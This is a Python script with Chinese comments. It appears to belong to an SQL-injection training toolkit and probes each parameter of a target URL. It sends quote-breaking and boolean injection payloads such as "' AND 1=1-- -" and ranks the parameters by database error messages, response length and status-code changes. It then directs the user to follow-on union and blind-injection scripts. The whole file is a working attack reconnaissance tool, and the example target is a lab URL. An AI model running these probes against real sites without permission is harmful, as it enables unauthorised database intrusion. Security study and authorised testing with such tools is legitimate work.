#!/usr/bin/env python3
# -*- coding: utf-8 -*-
import os, sys
sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from sqli_common import *
"""
参数探针 —— 先搞清楚"哪个参数有戏"
------------------------------------------------------------------
拿到 http://x/y?id=1&name=a 这种网址，别急着上 sqlmap。
逐个参数换成探针，看三件事：报错变没变、长度变没变、状态码变没变。
三者里报错最值钱：数据库把错误吐回页面，等于直接告诉你"我在这儿"。
"""
import argparse, urllib.parse

# 探针分两段：先试"破坏语法"的，再试"逻辑真假"的。
# 顺序有讲究 —— 先轻后重，防止一上来就被 WAF 封。
# 逻辑探针必须自己先闭合引号（以前写成 "AND 1=1"，字符型注入里 1AND 根本不是合法条件，
# 结果真假对照永远测不出东西）。三套闭合都覆盖：单引号 / 双引号 / 数字型。
BREAKERS = ["'", '"', "\\", ")", "')", "';", "'-- -"]
LOGICS = ["' AND 1=1-- -", "' AND 1=2-- -",
          "\" AND 1=1-- -", "\" AND 1=2-- -",
          " AND 1=1-- -", " AND 1=2-- -"]

def probe_one(url, base_params, key, probe, timeout, headers, method):
    p = dict(base_params)
    p[key] = (p[key] or "1") + probe
    # 原 URL 自带 ?wllm=1，不剥掉再传 params 会拼成 ?wllm=1&wllm=1%27...
    # PHP 取最后一个所以碰巧没事，Flask/Go 取第一个就会一直探到原值。
    u = urllib.parse.urlparse(url)
    clean = urllib.parse.urlunparse(u._replace(query=""))
    r = http(clean, method=method, params=p, headers=headers, timeout=timeout, retries=1)
    r.probe = probe          # score() 用元数据配对真假，不再拿 URL 文本去 grep（会被 urlencode 成 %3D/+）
    return r

def score(results, base):
    """可疑度打分。为什么这么定权重：
       报错 = 直接证据（数据库自己承认）→ 最高分
       长度差 = 间接证据（回显内容变了）→ 次之
       状态码差 = 最弱（可能只是路由 404）→ 最低
       真假差异 = 布尔盲注的苗头，单独加分"""
    s = 0
    reasons = []
    errs = [x for x in results if guess_dbms(x.text)]
    if errs:
        s += 10
        reasons.append("报错:" + guess_dbms(errs[0].text))
    lens = [x.length for x in results if x.status]
    if lens:
        span = max(lens) - min(lens)
        if span > max(30, base.length * 0.15):
            s += 4
            reasons.append("长度波动%d" % span)
    codes = {x.status for x in results if x.status}
    if len(codes) > 1:
        s += 3
        reasons.append("状态码" + "/".join(str(c) for c in sorted(codes)))
    # 按 probe 元数据把 "=1" 和 "=2" 配对；同一闭合方式配同一对
    t = [x for x in results if "=1" in getattr(x, "probe", "")]
    f = [x for x in results if "=2" in getattr(x, "probe", "")]
    for a, b in zip(t, f):
        if abs(a.length - b.length) > 20:
            s += 5
            reasons.append("真假差%d" % abs(a.length - b.length))
            break
    return s, reasons

def main():
    ap = argparse.ArgumentParser(
        description="参数探针：给一个带参数的 URL，逐个参数打注入探针，按可疑度排出顺序。",
        epilog="例：python 01_probe/param_scan.py --url \"http://lab/vuln/get?id=1\"")
    ap.add_argument("--url", required=True, help="目标 URL（带参数）。这是唯一必填项")
    ap.add_argument("--method", default="GET", choices=["GET", "POST"], help="请求方法，默认 GET")
    ap.add_argument("--cookie", help="Cookie 字符串，形如 a=1; b=2")
    ap.add_argument("--header", action="append", help="附加请求头，可写多次：--header 'X-Forwarded-For: 1.1.1.1'")
    ap.add_argument("--timeout", type=float, default=10, help="单次请求超时秒数，默认 10")
    ap.add_argument("--json", action="store_true", help="改为输出 JSON（方便喂给别的脚本）")
    a = ap.parse_args()

    headers = {}
    for h in (a.header or []):
        if ":" in h:
            k, v = h.split(":", 1)
            headers[k.strip()] = v.strip()
    if a.cookie:
        headers["Cookie"] = a.cookie

    u = urllib.parse.urlparse(a.url)
    base_params = {k: (v[0] if isinstance(v, list) else v)
                   for k, v in urllib.parse.parse_qs(u.query, keep_blank_values=True).items()}
    if not base_params:
        die("这个 URL 没有参数，没什么可探的。换个带 ?a=1 的地址，或者用 header_scan.py 试请求头")

    info("目标 %s" % a.url)
    info("参数 %s" % ", ".join(base_params))
    base = http(a.url, method=a.method, headers=headers, timeout=a.timeout)
    ok("基线 %d / %dB / %.0fms" % (base.status, base.length, base.elapsed * 1000))
    base_db = guess_dbms(base.text)
    if base_db:
        warn("基线响应里就有数据库报错（%s），这站可能一直报错，探针信号会变弱" % base_db)

    rows, detail = [], []
    for key in base_params:
        allr = []
        for probe in BREAKERS + LOGICS:
            r = probe_one(a.url, base_params, key, probe, a.timeout, headers, a.method)
            allr.append(r)
            detail.append({"param": key, "probe": probe, "status": r.status,
                           "len": r.length, "err": bool(guess_dbms(r.text))})
        sc, rs = score(allr, base)
        rows.append([key, sc, " ".join(rs) or "-"])

    rows.sort(key=lambda x: -x[1])
    if a.json:
        json_out({"url": a.url, "base": {"status": base.status, "len": base.length},
                  "ranking": [{"param": r[0], "score": r[1], "why": r[2]} for r in rows],
                  "probes": detail})
        return

    print()
    table(rows, ["参数", "可疑度", "依据"])
    print()
    if rows and rows[0][1] >= 9:
        ok("最可疑：%s —— 直接上 02_union/orderby_probe.py 摸列数" % rows[0][0])
    elif rows:
        warn("都没爆出报错，可能是盲注：用 04_bool/bool_compare.py 找判据")
    info("本次共 %d 次请求" % (len(detail) + 1))

if __name__ == "__main__":
    main()
